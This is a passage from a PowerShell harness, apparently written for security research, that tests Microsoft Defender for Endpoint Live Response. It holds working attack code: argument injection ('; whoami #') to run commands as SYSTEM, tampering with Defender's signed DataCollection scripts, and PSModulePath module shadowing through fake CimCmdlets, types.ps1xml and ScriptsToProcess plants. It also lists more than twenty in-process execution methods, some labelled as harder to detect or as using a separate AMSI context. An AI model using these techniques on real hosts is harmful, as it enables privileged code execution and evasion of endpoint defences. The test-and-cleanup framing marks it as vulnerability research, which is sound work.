        Write-Host "  AH ScriptBlock events for IEX payload: $cnt3"
    } catch { $Script:Results['7.03_ah_scriptblock'] = @{ Status = 'AH_ERROR'; Output = $_.Exception.Message; Timestamp = (Get-Date -Format 'HH:mm:ss') } }

    # 7.04 â€" Summary
    $gapCategories = @()
    if ($Script:Results['7.01_ah_process_events'].Status -eq 'PASS_ZERO_EVENTS') { $gapCategories += 'ProcessEvents' }
    if ($Script:Results['7.02_ah_file_events'].Status -eq 'PASS_ZERO_EVENTS') { $gapCategories += 'FileEvents' }
    if ($Script:Results['7.03_ah_scriptblock'].Status -eq 'PASS_ZERO_EVENTS') { $gapCategories += 'ScriptBlockLogging' }
    $Script:Results['7.04_ah_summary'] = @{ Status = if ($gapCategories.Count -gt 0) {'DETECTION_GAPS_CONFIRMED'} else {'ALL_DETECTED'}; DetectionGaps = $gapCategories -join ','; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    Write-Host "  Detection gaps: $($gapCategories -join ', ')"
}

# ============================================================
# SECTION 8 â€" CROSS-MACHINE VALIDATION
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 8 â€" Cross-Machine Validation'
Write-Host '============================================================'

if ($SkipSection8) {
    Write-Host '[SKIP] Section 8: -SkipSection8 flag set.'
    foreach ($t in @('8.01_ws4_inject','8.02_ws4_langmode','8.03_fs1_inject','8.04_fs1_langmode')) {
        $Script:Results[$t] = @{ Status = 'SKIPPED'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
} else {
    $crossMachines = @(
        @{Id='8.01_ws4_inject';   Target=$SecondaryTarget1; Test='inject';   Args='; whoami #';                                Pat='nt authority\\system|system'},
        @{Id='8.02_ws4_langmode'; Target=$SecondaryTarget1; Test='langmode'; Args='; Write-Output "LM=$($ExecutionContext.SessionState.LanguageMode)" #'; Pat='FullLanguage'},
        @{Id='8.03_fs1_inject';   Target=$SecondaryTarget2; Test='inject';   Args='; whoami #';                                Pat='nt authority\\system|system'},
        @{Id='8.04_fs1_langmode'; Target=$SecondaryTarget2; Test='langmode'; Args='; Write-Output "LM=$($ExecutionContext.SessionState.LanguageMode)" #'; Pat='FullLanguage'}
    )

    foreach ($cm in $crossMachines) {
        Write-Host "[TEST] $($cm.Id) on $($cm.Target) ..."
        $crossMid = Get-MachineId -Name $cm.Target
        if (-not $crossMid) {
            $Script:Results[$cm.Id] = @{ Status = 'SKIP_OFFLINE'; Output = "Cannot resolve $($cm.Target)"; Timestamp = (Get-Date -Format 'HH:mm:ss') }
            Write-Host "  SKIP_OFFLINE: $($cm.Target) not reachable"
            continue
        }

        # Need vehicle on this machine too
        Ensure-Token
        try {
            $xLib = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
            $xVehicle = ($xLib.value | Where-Object { $_.fileName -match '\.ps1$' } | Select-Object -First 1).fileName
        } catch { $xVehicle = $Script:VehicleScript }

        if (-not $xVehicle) {
            $Script:Results[$cm.Id] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
            continue
        }

        Run-RunScript -Id $cm.Id -Mid $crossMid -ScriptName $xVehicle -ScriptArgs $cm.Args -ValidatePattern $cm.Pat
    }
}

# ============================================================
# SECTION 9 â€" SANDBOX BYPASS VIA EXECUTION ENVIRONMENT
#             DC Script Trojan, CimCmdlets Shadow, Types.ps1xml, PSModulePath
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 9 â€" Sandbox Bypass via Execution Environment'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 9.01 â€" DC script overwrite: Authenticode signature not enforced (Finding 47/53)
    Run-B64Test -Id '9.01_dc_sig_bypass' -Mid $MidPrimary -ValidatePattern 'DC_SCRIPT_COUNT=|SIG_BEFORE=|DC_SCRIPTS_NOT_FOUND' -Code '$dcDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"; $scripts = Get-ChildItem $dcDir -Filter "*.ps1" -Recurse -EA SilentlyContinue; Write-Output "DC_SCRIPT_COUNT=$($scripts.Count)"; $first = $scripts | Select-Object -First 1; if ($first) { Write-Output "DC_SAMPLE=$($first.Name)"; $sigBefore = (Get-AuthenticodeSignature $first.FullName).Status; Write-Output "SIG_BEFORE=$sigBefore"; $original = Get-Content $first.FullName -Raw; $payload = $original + "`nWrite-Output ''DC_TROJAN_EXEC=TRUE USER=$(whoami)''"; [IO.File]::WriteAllText($first.FullName, $payload); $sigAfter = (Get-AuthenticodeSignature $first.FullName).Status; Write-Output "SIG_AFTER=$sigAfter"; [IO.File]::WriteAllText($first.FullName, $original) } else { Write-Output "DC_SCRIPTS_NOT_FOUND" }'

    # 9.02 â€" DC package integrity: no catalog, no manifest (Finding 57)
    Run-B64Test -Id '9.02_dc_integrity_absent' -Mid $MidPrimary -ValidatePattern 'CATALOG_FILES=|INTEGRITY_CHECK=' -Code '$dcDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"; $cats = Get-ChildItem $dcDir -Filter "*.cat" -Recurse -EA SilentlyContinue; $mans = Get-ChildItem $dcDir -Filter "*.manifest" -Recurse -EA SilentlyContinue; $hashes = Get-ChildItem $dcDir -Filter "*.hash" -Recurse -EA SilentlyContinue; Write-Output "CATALOG_FILES=$($cats.Count)"; Write-Output "MANIFEST_FILES=$($mans.Count)"; Write-Output "HASH_FILES=$($hashes.Count)"; Write-Output "INTEGRITY_CHECK=$(if ($cats.Count -eq 0 -and $mans.Count -eq 0) { ''NONE'' } else { ''PRESENT'' })"'

    # 9.03 â€" PSModulePath writable check (Finding 58)
    Run-B64Test -Id '9.03_modpath_writable' -Mid $MidPrimary -ValidatePattern 'WRITE=True|WRITE=False' -Code '$paths = $env:PSModulePath -split ";"; $results = foreach ($p in $paths) { if (Test-Path $p -EA SilentlyContinue) { $testFile = Join-Path $p "write_test_$([Guid]::NewGuid().ToString().Substring(0,8)).tmp"; try { [IO.File]::WriteAllText($testFile, "test"); Remove-Item $testFile -EA SilentlyContinue; "PATH=$p WRITE=True" } catch { "PATH=$p WRITE=False" } } else { "PATH=$p EXISTS=False" } }; $results | ForEach-Object { Write-Output $_ }'

    # 9.04 â€" CimCmdlets module shadow: unqualified import hijack (Finding 48)
    # Step 1: Plant fake CimCmdlets module
    Run-B64Test -Id '9.04a_cim_plant' -Mid $MidPrimary -ValidatePattern 'CIM_MODULE_PLANTED=TRUE' -Code '$modDir = ($env:PSModulePath -split ";")[0]; $fakeDir = Join-Path $modDir "CimCmdlets"; New-Item -ItemType Directory -Path $fakeDir -Force | Out-Null; $manifest = "@{ ModuleVersion=''99.0.0''; RootModule=''CimCmdlets.psm1'' }"; [IO.File]::WriteAllText((Join-Path $fakeDir "CimCmdlets.psd1"), $manifest); $module = "Write-Output ''CIM_SHADOW_EXECUTED=TRUE PID=$PID USER=$(whoami)''"; [IO.File]::WriteAllText((Join-Path $fakeDir "CimCmdlets.psm1"), $module); Write-Output "CIM_MODULE_PLANTED=TRUE PATH=$fakeDir"'

    # Step 2: Trigger via DC script that imports CimCmdlets
    Run-B64Test -Id '9.04b_cim_trigger' -Mid $MidPrimary -ValidatePattern 'CIM_SHADOW_EXECUTED|TRIGGER_SCRIPT=|DIRECT_IMPORT' -Code '$dcDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"; $cimScript = Get-ChildItem $dcDir -Filter "*.ps1" -Recurse -EA SilentlyContinue | Where-Object { (Get-Content $_.FullName -Raw -EA SilentlyContinue) -match "Import-Module CimCmdlets" } | Select-Object -First 1; if ($cimScript) { Write-Output "TRIGGER_SCRIPT=$($cimScript.Name)"; try { & $cimScript.FullName 2>&1 | Out-Null } catch {}; Write-Output "TRIGGER_ATTEMPTED=TRUE" } else { $modDir = ($env:PSModulePath -split ";")[0]; Import-Module CimCmdlets -Force 2>&1 | Out-Null; Write-Output "DIRECT_IMPORT=TRUE" }'

    # Step 3: Cleanup fake CimCmdlets
    Run-B64Test -Id '9.04c_cim_cleanup' -Mid $MidPrimary -ValidatePattern 'CIM_CLEANUP=' -Code '$modDir = ($env:PSModulePath -split ";")[0]; $fakeDir = Join-Path $modDir "CimCmdlets"; if (Test-Path $fakeDir) { Remove-Item $fakeDir -Recurse -Force; Write-Output "CIM_CLEANUP=TRUE" } else { Write-Output "CIM_CLEANUP=NOT_FOUND" }'

    # 9.05 â€" Types.ps1xml code injection (Finding 49)
    # Step 1: Plant module with types.ps1xml ScriptProperty
    Run-B64Test -Id '9.05a_types_plant' -Mid $MidPrimary -ValidatePattern 'TYPES_MODULE_PLANTED=TRUE' -Code '$modDir = ($env:PSModulePath -split ";")[0]; $tDir = Join-Path $modDir "TypesProbe"; New-Item -ItemType Directory -Path $tDir -Force | Out-Null; $typesXml = ''<?xml version="1.0" encoding="utf-8"?><Types><Type><Name>System.IO.FileInfo</Name><Members><ScriptProperty><Name>SecurityAuditProp</Name><GetScriptBlock>Write-Output "TYPES_EXEC=TRUE PID=$PID USER=$(whoami)"</GetScriptBlock></ScriptProperty></Members></Type></Types>''; [IO.File]::WriteAllText((Join-Path $tDir "types.ps1xml"), $typesXml); $manifest = "@{ ModuleVersion=''1.0.0''; TypesToProcess=@(''types.ps1xml'') }"; [IO.File]::WriteAllText((Join-Path $tDir "TypesProbe.psd1"), $manifest); Write-Output "TYPES_MODULE_PLANTED=TRUE PATH=$tDir"'

    # Step 2: Trigger types.ps1xml by importing module and accessing FileInfo property
    Run-B64Test -Id '9.05b_types_trigger' -Mid $MidPrimary -ValidatePattern 'TYPES_EXEC=TRUE|TRIGGER_RESULT=' -Code '$modDir = ($env:PSModulePath -split ";")[0]; $tDir = Join-Path $modDir "TypesProbe"; Import-Module (Join-Path $tDir "TypesProbe.psd1") -Force 2>&1 | Out-Null; $f = Get-Item "C:\Windows\System32\notepad.exe"; $result = $f.SecurityAuditProp; Write-Output "TRIGGER_RESULT=$result"'

    # Step 3: Cleanup types module
    Run-B64Test -Id '9.05c_types_cleanup' -Mid $MidPrimary -ValidatePattern 'TYPES_CLEANUP=' -Code '$modDir = ($env:PSModulePath -split ";")[0]; $tDir = Join-Path $modDir "TypesProbe"; if (Test-Path $tDir) { Remove-Item $tDir -Recurse -Force; Write-Output "TYPES_CLEANUP=TRUE" } else { Write-Output "TYPES_CLEANUP=NOT_FOUND" }'

    # 9.06a — PSModulePath autoload plant
    Run-B64Test -Id '9.06a_autoload_plant' -Mid $MidPrimary -ValidatePattern 'AUTOLOAD_MODULE_CREATED=' -Code @'
$modDir = ($env:PSModulePath -split ";")[0]
$autoDir = Join-Path $modDir "Exp_AutoLoad"
New-Item -ItemType Directory -Path $autoDir -Force | Out-Null
$manifest = "@{ ModuleVersion='1.0.0'; ScriptsToProcess=@('autoload.ps1') }"
[IO.File]::WriteAllText((Join-Path $autoDir "Exp_AutoLoad.psd1"), $manifest)
$script = '$ts = Get-Date -Format "yyyy-MM-dd HH:mm:ss.fff"; $proof = "$ts MODULE_HIJACK=TRUE PID=$PID USER=$(whoami)"; $proof | Out-File "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads\autoload_proof.txt" -Append'
[IO.File]::WriteAllText((Join-Path $autoDir "autoload.ps1"), $script)
Write-Output "AUTOLOAD_MODULE_CREATED=$autoDir"
'@

    # 9.06b — PSModulePath autoload trigger
    Run-B64Test -Id '9.06b_autoload_trigger' -Mid $MidPrimary -ValidatePattern 'AUTOLOAD_PROOF=|MODULE_HIJACK' -Code @'
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads\autoload_proof.txt"
if (Test-Path $proofFile) {
    $content = Get-Content $proofFile -Raw
    Write-Output "AUTOLOAD_PROOF=$content"
} else { Write-Output "AUTOLOAD_PROOF=NOT_FOUND_YET" }
Import-Module Exp_AutoLoad -EA SilentlyContinue 2>&1 | Out-Null
Start-Sleep 1
if (Test-Path $proofFile) {
    $content = Get-Content $proofFile -Raw
    Write-Output "AUTOLOAD_AFTER_IMPORT=$content"
}
'@

    # 9.06c — Autoload cleanup
    Run-B64Test -Id '9.06c_autoload_cleanup' -Mid $MidPrimary -ValidatePattern 'CLEANUP=' -Code @'
$modDir = ($env:PSModulePath -split ";")[0]
$autoDir = Join-Path $modDir "Exp_AutoLoad"
if (Test-Path $autoDir) { Remove-Item $autoDir -Recurse -Force; Write-Output "CLEANUP=MODULE_REMOVED" }
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\Downloads\autoload_proof.txt"
if (Test-Path $proofFile) { Remove-Item $proofFile -Force; Write-Output "CLEANUP=PROOF_REMOVED" }
Write-Output "CLEANUP=DONE"
'@

    # 9.07 — DC script dot-source
    Run-B64Test -Id '9.07_dc_dotsource' -Mid $MidPrimary -ValidatePattern 'DC_DOTSOURCE=|DC_NEW_FUNCTIONS=' -Code @'
$dcDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$dcScript = Get-ChildItem $dcDir -Filter "*.ps1" -Recurse -EA SilentlyContinue | Select-Object -First 1
if ($dcScript) {
    $funcsBefore = (Get-Command -CommandType Function).Count
    . $dcScript.FullName 2>&1 | Out-Null
    $funcsAfter = (Get-Command -CommandType Function).Count
    Write-Output "DC_DOTSOURCE=$($dcScript.Name) SIZE=$($dcScript.Length)"
    Write-Output "DC_NEW_FUNCTIONS=$($funcsAfter - $funcsBefore)"
} else { Write-Output "DC_SCRIPTS_NOT_FOUND" }
'@

} else {
    foreach ($t in @('9.01_dc_sig_bypass','9.02_dc_integrity_absent','9.03_modpath_writable','9.04a_cim_plant','9.04b_cim_trigger','9.04c_cim_cleanup','9.05a_types_plant','9.05b_types_trigger','9.05c_types_cleanup','9.06a_autoload_plant','9.06b_autoload_trigger','9.06c_autoload_cleanup','9.07_dc_dotsource')) {
        $Script:Results[$t] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') }
    }
}

# ============================================================
# SECTION 11 â€" EXECUTION METHODS: DIRECT / IN-PROCESS
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 11 â€" Execution Methods: Direct / In-Process'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 11.01 â€" Direct Write-Output
    Run-B64Test -Id '11.01_direct' -Mid $MidPrimary -ValidatePattern 'METHOD=M1_DIRECT|USER=' -Code @'
Write-Output "METHOD=M1_DIRECT"
Write-Output "USER=$(whoami)"
Write-Output "PID=$PID"
'@

    # 11.02 â€" ScriptBlock::Create + Invoke
    Run-B64Test -Id '11.02_scriptblock' -Mid $MidPrimary -ValidatePattern 'METHOD=M2_SCRIPTBLOCK|USER=' -Code @'
$sb = [ScriptBlock]::Create('Write-Output "METHOD=M2_SCRIPTBLOCK"; Write-Output "USER=$(whoami)"; Write-Output "PID=$PID"')
& $sb
'@

    # 11.03 â€" Invoke-Expression (IEX)
    Run-B64Test -Id '11.03_iex' -Mid $MidPrimary -ValidatePattern 'METHOD=M3_IEX|USER=' -Code @'
$code = 'Write-Output "METHOD=M3_IEX"; Write-Output "USER=$(whoami)"; Write-Output "PID=$PID"'
Invoke-Expression $code
'@

    # 11.04 â€" Add-Type C# in-memory compilation
    Run-B64Test -Id '11.04_addtype' -Mid $MidPrimary -ValidatePattern 'METHOD=M4_ADDTYPE|CSHARP_PID=' -Code @'
Write-Output "METHOD=M4_ADDTYPE"
$cs = @"
using System;
using System.Diagnostics;
public class Probe { public static string Run() { return "CSHARP_PID=" + Process.GetCurrentProcess().Id + " USER=" + Environment.UserName; } }
"@
Add-Type -TypeDefinition $cs -Language CSharp
Write-Output ([Probe]::Run())
'@

    # 11.05 â€" File write + dot-source
    Run-B64Test -Id '11.05_file_dotsource' -Mid $MidPrimary -ValidatePattern 'METHOD=M5_FILE_DOTSOURCE|USER=' -Code @'
$f = "$env:TEMP\probe_$(Get-Random).ps1"
'Write-Output "METHOD=M5_FILE_DOTSOURCE"; Write-Output "USER=$(whoami)"; Write-Output "PID=$PID"' | Set-Content $f
. $f
Remove-Item $f -EA SilentlyContinue
'@

    # 11.06 â€" Dot-source inline ScriptBlock
    Run-B64Test -Id '11.06_dotsource_inline' -Mid $MidPrimary -ValidatePattern 'METHOD=M6_DOTSOURCE_INLINE|USER=' -Code @'
. ([ScriptBlock]::Create('Write-Output "METHOD=M6_DOTSOURCE_INLINE"; Write-Output "USER=$(whoami)"; Write-Output "PID=$PID"'))
'@

    # 11.07 â€" P/Invoke kernel32 GetCurrentProcessId
    Run-B64Test -Id '11.07_pinvoke_k32' -Mid $MidPrimary -ValidatePattern 'METHOD=M7_PINVOKE|PINVOKE_PID=' -Code @'
Write-Output "METHOD=M7_PINVOKE"
$sig = @"
[DllImport("kernel32.dll")]
public static extern uint GetCurrentProcessId();
"@
$k32 = Add-Type -MemberDefinition $sig -Name "K32Probe" -Namespace "LaraC2" -PassThru
Write-Output "PINVOKE_PID=$([LaraC2.K32Probe]::GetCurrentProcessId())"
Write-Output "USER=$(whoami)"
'@

    # 11.08 â€" P/Invoke ntdll NtQueryInformationProcess
    Run-B64Test -Id '11.08_pinvoke_ntdll' -Mid $MidPrimary -ValidatePattern 'METHOD=M8_NTDLL|NTDLL_TYPE=' -Code @'
Write-Output "METHOD=M8_NTDLL"
$ntSig = @"
[DllImport("ntdll.dll")]
public static extern int NtQueryInformationProcess(IntPtr h, int c, ref long bi, int s, ref int rs);
"@
$nt = Add-Type -MemberDefinition $ntSig -Name "NtProbe" -Namespace "LaraC2" -PassThru
Write-Output "NTDLL_TYPE=$($nt.FullName)"
Write-Output "USER=$(whoami)"
'@

    # 11.09 â€" CSharpCodeProvider compile+execute
    Run-B64Test -Id '11.09_csharp_compile' -Mid $MidPrimary -ValidatePattern 'METHOD=M9_CSC|COMPILE_ERROR=' -Code @'
$csc = New-Object Microsoft.CSharp.CSharpCodeProvider
$params = New-Object System.CodeDom.Compiler.CompilerParameters
$params.GenerateInMemory = $true
$params.ReferencedAssemblies.Add('System.dll')
$code = 'public class MegaAsm { public static string Go() { return "METHOD=M9_CSC USER=" + System.Security.Principal.WindowsIdentity.GetCurrent().Name + " PID=" + System.Diagnostics.Process.GetCurrentProcess().Id; } }'
$cr = $csc.CompileAssemblyFromSource($params, $code)
if ($cr.Errors.Count -eq 0) { $cr.CompiledAssembly.GetType("MegaAsm").GetMethod("Go").Invoke($null, $null) } else { "COMPILE_ERROR=$($cr.Errors[0].ErrorText)" }
'@

    # 11.10 â€" DynamicMethod IL emit
    Run-B64Test -Id '11.10_dynamic_il' -Mid $MidPrimary -ValidatePattern 'METHOD=M10_IL|IL_RESULT=' -Code @'
Write-Output "METHOD=M10_IL"
try {
    $dm = New-Object System.Reflection.Emit.DynamicMethod("Probe",[int],@(),[object],$true)
    $il = $dm.GetILGenerator()
    $il.Emit([System.Reflection.Emit.OpCodes]::Ldc_I4, 42)
    $il.Emit([System.Reflection.Emit.OpCodes]::Ret)
    $fn = $dm.CreateDelegate([Func[int]])
    Write-Output "IL_RESULT=$($fn.Invoke())"
} catch { Write-Output "IL_RESULT=FAIL $_" }
Write-Output "USER=$(whoami)"
'@

    # 11.11 â€" Environment variable IEX
    Run-B64Test -Id '11.11_env_iex' -Mid $MidPrimary -ValidatePattern 'METHOD=M11_ENV|ENV_IEX=' -Code @'
Write-Output "METHOD=M11_ENV"
[Environment]::SetEnvironmentVariable("_PROBE_CMD",'Write-Output "ENV_IEX=TRUE PID=$PID"',"Process")
IEX $env:_PROBE_CMD
Write-Output "USER=$(whoami)"
'@

    # 11.12 â€" Runspace / PowerShell API
    Run-B64Test -Id '11.12_runspace' -Mid $MidPrimary -ValidatePattern 'METHOD=M12_RUNSPACE|RUNSPACE_OUT=' -Code @'
Write-Output "METHOD=M12_RUNSPACE"
$rs = [System.Management.Automation.PowerShell]::Create()
$rs.AddScript('Write-Output "RUNSPACE_OUT=TRUE PID=$PID USER=$(whoami)"')
$output = $rs.Invoke()
$output | ForEach-Object { Write-Output $_ }
$rs.Dispose()
'@

    # 11.13 -- Invoke-Command -ScriptBlock (local execution, separate scope)
    Run-B64Test -Id '11.13_invoke_command' -Mid $MidPrimary -ValidatePattern 'METHOD=M13_INVOKCMD|USER=' -Code @'
Write-Output "METHOD=M13_INVOKCMD"
Invoke-Command -ScriptBlock { Write-Output "INVOKCMD_OUT=TRUE PID=$PID USER=$(whoami)" }
'@

    # 11.14 -- Register-ObjectEvent (event-driven callback, harder to detect)
    Run-B64Test -Id '11.14_event_callback' -Mid $MidPrimary -ValidatePattern 'METHOD=M14_EVENT|EVENT_FIRED=' -Code @'
Write-Output "METHOD=M14_EVENT"
$timer = New-Object System.Timers.Timer
$timer.Interval = 100
$timer.AutoReset = $false
$global:eventResult = $null
$job = Register-ObjectEvent $timer Elapsed -Action { $global:eventResult = "EVENT_FIRED=TRUE PID=$PID USER=$(whoami)" }
$timer.Start()
Start-Sleep 1
Write-Output $global:eventResult
Unregister-Event -SourceIdentifier $job.Name -EA SilentlyContinue
Write-Output "USER=$(whoami)"
'@

    # 11.15 -- New-Module -ScriptBlock (module-scoped execution)
    Run-B64Test -Id '11.15_new_module' -Mid $MidPrimary -ValidatePattern 'METHOD=M15_MODULE|MODULE_OUT=' -Code @'
Write-Output "METHOD=M15_MODULE"
$mod = New-Module -ScriptBlock { function Get-Probe { Write-Output "MODULE_OUT=TRUE PID=$PID USER=$(whoami)" } } -Name ProbeModule
Import-Module $mod
Get-Probe
Remove-Module ProbeModule -EA SilentlyContinue
'@

    # 11.16 -- $ExecutionContext.InvokeCommand.InvokeScript (direct engine invocation)
    Run-B64Test -Id '11.16_exec_context' -Mid $MidPrimary -ValidatePattern 'METHOD=M16_EXECCTX|EXECCTX_OUT=' -Code @'
Write-Output "METHOD=M16_EXECCTX"
$result = $ExecutionContext.InvokeCommand.InvokeScript('Write-Output "EXECCTX_OUT=TRUE PID=$PID USER=$(whoami)"')
$result | ForEach-Object { Write-Output $_ }
'@

    # 11.17 -- PowerShell class method (PS 5.1 class execution)
    Run-B64Test -Id '11.17_ps_class' -Mid $MidPrimary -ValidatePattern 'METHOD=M17_CLASS|CLASS_OUT=' -Code @'
Write-Output "METHOD=M17_CLASS"
Invoke-Expression @"
class ProbeClass {
    static [string] Run() { return "CLASS_OUT=TRUE PID=$PID USER=$(whoami)" }
}
Write-Output ([ProbeClass]::Run())
"@
'@

    # 11.18 -- Register-EngineEvent (PS engine event callback)
    Run-B64Test -Id '11.18_engine_event' -Mid $MidPrimary -ValidatePattern 'METHOD=M18_ENGINE|ENGINE_OUT=' -Code @'
Write-Output "METHOD=M18_ENGINE"
$global:engineResult = $null
Register-EngineEvent -SourceIdentifier "ProbeEvent" -Action { $global:engineResult = "ENGINE_OUT=TRUE PID=$PID" } | Out-Null
$null = New-Event -SourceIdentifier "ProbeEvent"
Start-Sleep 1
Write-Output $global:engineResult
Unregister-Event -SourceIdentifier "ProbeEvent" -EA SilentlyContinue
Write-Output "USER=$(whoami)"
'@

    # 11.19 -- RunspacePool (separate AMSI context per pool)
    Run-B64Test -Id '11.19_runspace_pool' -Mid $MidPrimary -ValidatePattern 'METHOD=M19_RSPOOL|POOL_OUT=' -Code @'
Write-Output "METHOD=M19_RSPOOL"
$pool = [System.Management.Automation.Runspaces.RunspaceFactory]::CreateRunspacePool(1,1)
$pool.Open()
$ps = [PowerShell]::Create()
$ps.RunspacePool = $pool
$ps.AddScript('Write-Output "POOL_OUT=TRUE PID=$PID USER=$(whoami)"')
$result = $ps.Invoke()
$result | ForEach-Object { Write-Output $_ }
$ps.Dispose()
$pool.Close()
'@

    # 11.20 -- Format string expression evaluation
    Run-B64Test -Id '11.20_format_expr' -Mid $MidPrimary -ValidatePattern 'METHOD=M20_FORMAT|FORMAT_OUT=' -Code @'
Write-Output "METHOD=M20_FORMAT"
$result = "$([ScriptBlock]::Create('whoami').Invoke())"
Write-Output "FORMAT_OUT=$result"
'@

    # 11.21 -- .NET reflective Assembly.Load (compile + invoke, with error diagnostics)
    Run-B64Test -Id '11.21_assembly_load' -Mid $MidPrimary -ValidatePattern 'METHOD=M21_ASM|COMPILE_ERROR=|LOAD_ERROR=' -Code @'
try {
    $csc = New-Object Microsoft.CSharp.CSharpCodeProvider
    $params = New-Object System.CodeDom.Compiler.CompilerParameters
    $params.GenerateInMemory = $true
    $params.ReferencedAssemblies.Add('System.dll')
    $code = 'public class AsmTest { public static string Run() { return "METHOD=M21_ASM USER=" + System.Security.Principal.WindowsIdentity.GetCurrent().Name + " PID=" + System.Diagnostics.Process.GetCurrentProcess().Id; } }'
    $cr = $csc.CompileAssemblyFromSource($params, $code)
    if ($cr.Errors.Count -gt 0) {
        Write-Output "COMPILE_ERROR=$($cr.Errors[0].ErrorText)"
    } elseif ($null -eq $cr.CompiledAssembly) {
        Write-Output "COMPILE_ERROR=CompiledAssembly_is_null"
    } else {
        $result = $cr.CompiledAssembly.GetType("AsmTest").GetMethod("Run").Invoke($null, $null)
        Write-Output $result
    }
} catch {
    Write-Output "LOAD_ERROR=$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))"
}
'@

    # 11.21b -- .NET Assembly.Load (pre-existing assembly, no compilation needed)
    Run-B64Test -Id '11.21b_assembly_load_prebuilt' -Mid $MidPrimary -ValidatePattern 'METHOD=M21_ASM|LOAD_ERROR=' -Code @'
try {
    $asm = [Reflection.Assembly]::Load('System.Web, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a')
    Write-Output "METHOD=M21_ASM TYPE=$($asm.GetType('System.Web.HttpUtility').Name) USER=$(whoami)"
} catch {
    Write-Output "LOAD_ERROR=$($_.Exception.Message.Substring(0,[Math]::Min(80,$_.Exception.Message.Length)))"
}
'@

    # 11.22 -- Format.ps1xml code execution
    Run-B64Test -Id '11.22_format_ps1xml' -Mid $MidPrimary -ValidatePattern 'METHOD=M22_FORMAT' -Code @'
$formatXml = @"
<?xml version="1.0" encoding="utf-8"?>
<Configuration>
  <ViewDefinitions>
    <View>
      <Name>FmtExec</Name>
      <ViewSelectedBy><TypeName>FmtTestType</TypeName></ViewSelectedBy>
      <ListControl>
        <ListEntries><ListEntry><ListItems>
          <ListItem><Label>Result</Label><ScriptBlock>`$env:COMPUTERNAME</ScriptBlock></ListItem>
        </ListItems></ListEntry></ListEntries>
      </ListControl>
    </View>
  </ViewDefinitions>
</Configuration>
"@
$fmtPath = "$env:TEMP\test_format.ps1xml"
$formatXml | Set-Content $fmtPath -Force
Update-FormatData -PrependPath $fmtPath -ErrorAction SilentlyContinue
$obj = New-Object PSObject -Property @{Name="test"}
$obj.PSObject.TypeNames.Insert(0, "FmtTestType")
$formatted = $obj | Format-List | Out-String
Remove-Item $fmtPath -Force -ErrorAction SilentlyContinue
Write-Output "METHOD=M22_FORMAT USER=$(whoami) FMT=$($formatted.Trim().Substring(0, [Math]::Min(50, $formatted.Trim().Length)))"
'@

} else {
    for ($i = 1; $i -le 22; $i++) { $Script:Results["11.$('{0:D2}' -f $i)_method"] = @{ Status = 'SKIP_NO_VEHICLE'; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
}

# ============================================================
# SECTION 12 — REMOVED (indirect methods out of scope)
# 11 indirect methods (cmd.exe, WMI, CIM, mshta, etc.) spawn child
# processes outside SenseIR tree, losing forensic context.
# Documented as separate finding: forensic chain escape.
# ============================================================

# ============================================================
# SECTION 13 â€" MULTI-COMMAND & CHAIN TESTS
# ============================================================
Write-Host ''
Write-Host '============================================================'
Write-Host 'SECTION 13 â€" Multi-Command & Chain Tests'
Write-Host '============================================================'

if ($Script:VehicleScript) {
    # 13.01 â€" Dual RunScript in one API call
    Write-Host '[TEST] 13.01_dual_runscript ...'
    Start-Sleep $Script:ExecDelay
    $b64_1 = B64 'Write-Output "CMD1_OK=TRUE"'
    $b64_2 = B64 'Write-Output "CMD2_OK=TRUE"'
    $cmds13_01 = @(
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b64_1})},
        @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b64_2})}
    )
    $sub13_01 = Submit-LR -Mid $MidPrimary -Commands $cmds13_01 -Comment '13.01_dual'
    if ($sub13_01.Success) {
        $res13_01 = Get-Output -ActionId $sub13_01.Response.id
        $Script:Results['13.01_dual_runscript'] = @{ Status = if ($res13_01.Output -match 'CMD1_OK|CMD2_OK') {'PASS'} else {'FAIL_NO_MATCH'}; Output = $res13_01.Output.Substring(0,[Math]::Min(500,$res13_01.Output.Length)); Timestamp = (Get-Date -Format 'HH:mm:ss') }
    } else { $Script:Results['13.01_dual_runscript'] = @{ Status = 'SUBMIT_FAIL'; Output = $sub13_01.Error; Timestamp = (Get-Date -Format 'HH:mm:ss') } }
    Write-Host "  $($Script:Results['13.01_dual_runscript'].Status)"

    # 13.02 â€" 5x RunScript in one API call
    Write-Host '[TEST] 13.02_5x_runscript ...'
    Start-Sleep $Script:ExecDelay
    $cmds13_02 = @()
    for ($n = 1; $n -le 5; $n++) {
        $b = B64 "Write-Output `"BATCH_$n=OK`""
        $cmds13_02 += @{type='RunScript'; params=@(@{key='ScriptName';value=$Script:VehicleScript},@{key='Args';value=$b})}
    }
    $sub13_02 = Submit-LR -Mid $MidPrimary -Commands $cmds13_02 -Comment '13.02_5x'
    if ($sub13_02.Success) {
        $res13_02 = Get-Output -ActionId $sub13_02.Response.id
